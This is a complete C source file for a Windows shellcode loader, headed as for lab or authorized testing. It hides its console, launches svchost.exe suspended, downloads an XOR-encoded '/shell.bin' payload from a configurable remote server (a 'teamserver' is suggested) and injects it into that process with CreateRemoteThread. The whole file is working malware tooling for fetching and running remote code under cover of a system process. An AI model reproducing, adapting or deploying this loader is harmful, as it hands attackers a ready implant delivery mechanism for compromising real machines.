// ani_loader.c — WinHTTP download + XOR + remote inject (lab / authorized testing only)
#include <windows.h>
#include <winhttp.h>
#pragma comment(lib, "winhttp.lib")

#define XOR_KEY 0x69
#define SERVER L"CHANGE_ME"   /* e.g. teamserver or lab host */
#define PORT   8001
#define PATH   L"/shell.bin"

void xor_decrypt(BYTE* p, SIZE_T s) { for (SIZE_T i=0;i<s;i++) p[i]^=XOR_KEY; }

int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {
    ShowWindow(GetConsoleWindow(), SW_HIDE);

    WCHAR path[] = L"C:\\Windows\\System32\\svchost.exe";
    STARTUPINFOW si = {sizeof(si)};
    PROCESS_INFORMATION pi = {0};

    if (!CreateProcessW(path, NULL, NULL, NULL, FALSE, CREATE_SUSPENDED, NULL, NULL, &si, &pi))
        return 0;

    HINTERNET hSession = WinHttpOpen(NULL, WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY,0,0,0);
    HINTERNET hConnect = WinHttpConnect(hSession, SERVER, PORT, 0);
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", PATH, NULL,NULL,NULL,0);

    WinHttpSendRequest(hRequest,NULL,0,NULL,0,0,0);
    WinHttpReceiveResponse(hRequest,NULL);

    DWORD size = 0x500000, read, total = 0;
    WinHttpQueryHeaders(hRequest, WINHTTP_QUERY_CONTENT_LENGTH|WINHTTP_QUERY_FLAG_NUMBER,
                        NULL, &size, &(DWORD){sizeof(size)}, NULL);

    BYTE* sc = VirtualAlloc(NULL, size, MEM_COMMIT|MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    while (WinHttpReadData(hRequest, sc + total, size - total, &read) && read) total += read;

    WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession);
    if (total < 256) { TerminateProcess(pi.hProcess,0); return 0; }

    xor_decrypt(sc, total);

    LPVOID remote = VirtualAllocEx(pi.hProcess, NULL, total, MEM_COMMIT|MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    WriteProcessMemory(pi.hProcess, remote, sc, total, NULL);

    HANDLE hThread = CreateRemoteThread(pi.hProcess, NULL, 0, (LPTHREAD_START_ROUTINE)remote, NULL, 0, NULL);

    VirtualFree(sc, 0, MEM_RELEASE);
    if (hThread) CloseHandle(hThread);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);

    ExitProcess(0);
    return 0;
}